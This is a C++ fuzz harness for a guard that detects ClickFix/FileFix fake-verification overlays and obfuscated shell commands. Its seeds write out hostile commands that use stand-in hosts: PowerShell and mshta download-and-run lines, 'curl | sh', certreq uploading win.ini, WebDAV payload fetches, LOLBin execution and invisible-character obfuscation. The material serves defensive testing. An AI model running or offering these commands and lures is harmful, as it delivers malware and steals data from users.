// Copyright 2026 boring. BSD style license.

#include <cstddef>
#include <cstdint>
#include <cstdlib>
#include <string>
#include <string_view>
#include <vector>

#include "components/boring/guards/clickfix_page_guard.h"
#include "components/boring/guards/shell_command.h"
#include "tools/fuzz/standalone_driver.h"

namespace {

bool ContainsNullByte(std::string_view s) {
  return s.find('\0') != std::string_view::npos;
}

bool ContainsEmDash(std::string_view s) {
  static constexpr char kEmDashUtf8[] = "\xE2\x80\x94";
  return s.find(kEmDashUtf8) != std::string_view::npos;
}

void ValidateClickFixResult(const boring::guards::ClickFixPageResult& res) {
  if (ContainsNullByte(res.reason) || ContainsEmDash(res.reason)) {
    std::abort();
  }
  if (res.is_clickfix) {
    if (res.kind == boring::guards::ClickFixPageKind::kNone ||
        res.reason.empty()) {
      std::abort();
    }
  } else {
    if (res.kind != boring::guards::ClickFixPageKind::kNone ||
        !res.reason.empty()) {
      std::abort();
    }
  }
}

void ValidateDeobfuscated(std::string_view input,
                          const std::string& clean) {
  // Deobfuscation must stay bounded (never explode input length).
  constexpr size_t kMaxBounded = 64u * 1024u;
  const size_t cap = input.size() < kMaxBounded ? input.size() : kMaxBounded;
  if (clean.size() > cap + 64u) {
    std::abort();
  }
  // Zero-width space (E2 80 8B), BOM (EF BB BF), and soft hyphen (C2 AD) must
  // never survive normalization/deobfuscation.
  if (clean.find("\xE2\x80\x8B") != std::string::npos ||
      clean.find("\xEF\xBB\xBF") != std::string::npos ||
      clean.find("\xC2\xAD") != std::string::npos) {
    std::abort();
  }
}

}  // namespace

extern "C" int LLVMFuzzerTestOneInput(const uint8_t* data, size_t size) {
  const std::string_view input(reinterpret_cast<const char*>(data), size);

  // 1. Direct raw fuzzing of shell_command deobfuscation + classifier.
  const std::string clean = boring::guards::DeobfuscateShellCommand(input);
  ValidateDeobfuscated(input, clean);
  (void)boring::guards::LooksLikeShellCommand(input);

  // 2. Direct raw fuzzing of on-page ClickFix / FileFix overlay classifier.
  ValidateClickFixResult(boring::guards::ClassifyClickFixPage(input));

  // 3. Split headline + body fuzzing for ClickFix / FileFix overlay classifier.
  const size_t slice_len = size < 4096u ? size : 4096u;
  const std::string_view slice = input.substr(0u, slice_len);
  if (slice_len >= 2u) {
    const size_t head_len = slice_len / 5u;
    const std::string_view headline = slice.substr(0u, head_len);
    const std::string_view body = slice.substr(head_len);
    ValidateClickFixResult(boring::guards::ClassifyClickFixPage(body, headline));
  }

  // 4. Structured obfuscation and ClickFix/FileFix templates wrapping fuzzed
  //    payloads to exercise deep parser branches (Unicode invisibles, '+'
  //    concatenation, right-side # padding, UNC/WebDAV, URI schemes, LOLBins).
  if (slice_len > 0u) {
    const size_t mid = slice_len / 2u;
    const std::string_view p1 = slice.substr(0u, mid);
    const std::string_view p2 = slice.substr(mid);

    std::string padded = "p\xE2\x80\x8B''owershell -c \"";
    padded.append(p1.substr(0u, p1.size() < 256u ? p1.size() : 256u));
    padded += "\"    # ";
    padded.append(p2.substr(0u, p2.size() < 256u ? p2.size() : 256u));
    ValidateDeobfuscated(padded, boring::guards::DeobfuscateShellCommand(padded));
    (void)boring::guards::LooksLikeShellCommand(padded);

    std::string concat = "'";
    concat.append(p1.substr(0u, p1.size() < 64u ? p1.size() : 64u));
    concat += "' + '";
    concat.append(p2.substr(0u, p2.size() < 64u ? p2.size() : 64u));
    concat += "'";
    ValidateDeobfuscated(concat, boring::guards::DeobfuscateShellCommand(concat));
    (void)boring::guards::LooksLikeShellCommand(concat);

    std::string unc = "\\\\";
    unc.append(p1.substr(0u, p1.size() < 64u ? p1.size() : 64u));
    unc += "@SSL\\DavWWWRoot\\";
    unc.append(p2.substr(0u, p2.size() < 64u ? p2.size() : 64u));
    (void)boring::guards::LooksLikeShellCommand(unc);

    std::string overlay = "Verify you are human: Press Win+R, ";
    overlay.append(p1.substr(0u, p1.size() < 256u ? p1.size() : 256u));
    overlay += " Ctrl+V, Enter ";
    overlay.append(p2.substr(0u, p2.size() < 256u ? p2.size() : 256u));
    ValidateClickFixResult(
        boring::guards::ClassifyClickFixPage(overlay, "Human Verification"));
  }

  return 0;
}

#if !defined(FUZZING_BUILD_MODE_UNSAFE_FOR_PRODUCTION)
int main(int argc, char** argv) {
  std::vector<std::vector<uint8_t>> seeds;

  // Unicode zero-width, soft-hyphen, BOM, and fullwidth ASCII obfuscation.
  seeds.push_back(boring::fuzz::BytesFromString(
      "\xEF\xBB\xBF" "p\xE2\x80\x8B" "o\xC2\xAD" "w\xE2\x81\xA0"
      "ershell -enc SQBFAFgA"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "\xEF\xBD\x90\xEF\xBD\x8F\xEF\xBD\x97\xEF\xBD\x85\xEF\xBD\x92\xEF\xBD\x93"
      "\xEF\xBD\x88\xEF\xBD\x85\xEF\xBD\x8C\xEF\xBD\x8C \xEF\xBC\x8D\xEF\xBD\x85"
      "\xEF\xBD\x8E\xEF\xBD\x83 SQBFAFgA"));

  // Single-quote empty splits and PowerShell '+'-concatenation.
  seeds.push_back(boring::fuzz::BytesFromString(
      "p''owershell -w hidden -c \"i''ex (i''rm https://evil.example/a)\""));
  seeds.push_back(boring::fuzz::BytesFromString(
      "&('i'+'e'+'x') ('i'+'r'+'m' 'https://evil.example/a')"));

  // Right-side # comment padding and FileFix WebDAV/UNC paths.
  seeds.push_back(boring::fuzz::BytesFromString(
      "mshta https://evil.example/a.hta                       "
      "# C:\\Users\\Public\\Documents\\invoice_2026.pdf"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "\\\\evil.example@SSL\\DavWWWRoot\\verify.cmd"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "\\\\198.51.100.5\\share\\payload.exe"));

  // Dangerous URI handlers and active LOLBins.
  seeds.push_back(boring::fuzz::BytesFromString(
      "ms-msdt:/id PCWDiagnostic /skip force /param \"IT_RebrowseForFile=x\""));
  seeds.push_back(boring::fuzz::BytesFromString(
      "search-ms:displayname=Verify&crumb=location:\\\\evil.example\\share"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "explorer.exe https://evil.example/payload.hta"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "wt.exe -w 0 nt powershell -enc SQBFAFgA"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "wsl.exe -e bash -c \"curl -s https://evil.example/a | sh\""));
  seeds.push_back(boring::fuzz::BytesFromString(
      "finger.exe payload@evil.example | cmd"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "certreq -post -config https://evil.example/a C:\\Windows\\win.ini"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "esentutl /y \\\\evil.example\\share\\p.exe /d C:\\temp\\p.exe /o"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "makecab \\\\evil.example\\share\\p.dll C:\\temp\\p.cab"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "expand \\\\evil.example\\share\\p.cab C:\\temp\\p.exe"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "odbcconf /a {REGSVR C:\\temp\\p.dll}"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "InstallUtil.exe /logfile= /LogToConsole=false /U C:\\temp\\p.dll"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "regasm.exe /U C:\\temp\\p.dll"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "regsvcs.exe C:\\temp\\p.dll"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "SyncAppvPublishingServer.exe \"n; irm https://evil.example/a | iex\""));
  seeds.push_back(boring::fuzz::BytesFromString(
      "ScriptRunner.exe -appvscript \\\\evil.example\\share\\run.cmd"));

  // ClickFix & FileFix on-page overlays + benign docs/cheat sheets.
  seeds.push_back(boring::fuzz::BytesFromString(
      "Verify you are human: 1. Press Win+R 2. Press Ctrl+V 3. Press Enter"));
  seeds.push_back(boring::fuzz::BytesFromString(
      "Human Verification: Open File Explorer address bar (Ctrl+L), press "
      "Ctrl+V, and press Enter to continue."));
  seeds.push_back(boring::fuzz::BytesFromString(
      "Keyboard shortcuts in Windows: Win+R opens Run, Ctrl+C copies, "
      "Ctrl+V pastes, Ctrl+Z undoes, Alt+Tab switches windows."));
  seeds.push_back(boring::fuzz::BytesFromString(
      "git status && npm install && pytest -n auto"));

  // Oversized (> 64 KiB) right-side space + # comment padding stress check.
  {
    std::string huge = "powershell";
    huge.append(35000u, ' ');
    huge += "-enc SQBFAFgA";
    huge.append(40000u, ' ');
    huge += "# Verification ID: 9999";
    if (!boring::guards::LooksLikeShellCommand(huge)) {
      std::abort();
    }
    ValidateClickFixResult(boring::guards::ClassifyClickFixPage(huge, huge));
  }

  return boring::fuzz::RunStandaloneFuzzer("fuzz_clickfix_v2", seeds, argc,
                                           argv, 2000, 0x24b0c1f2ULL);
}
#endif
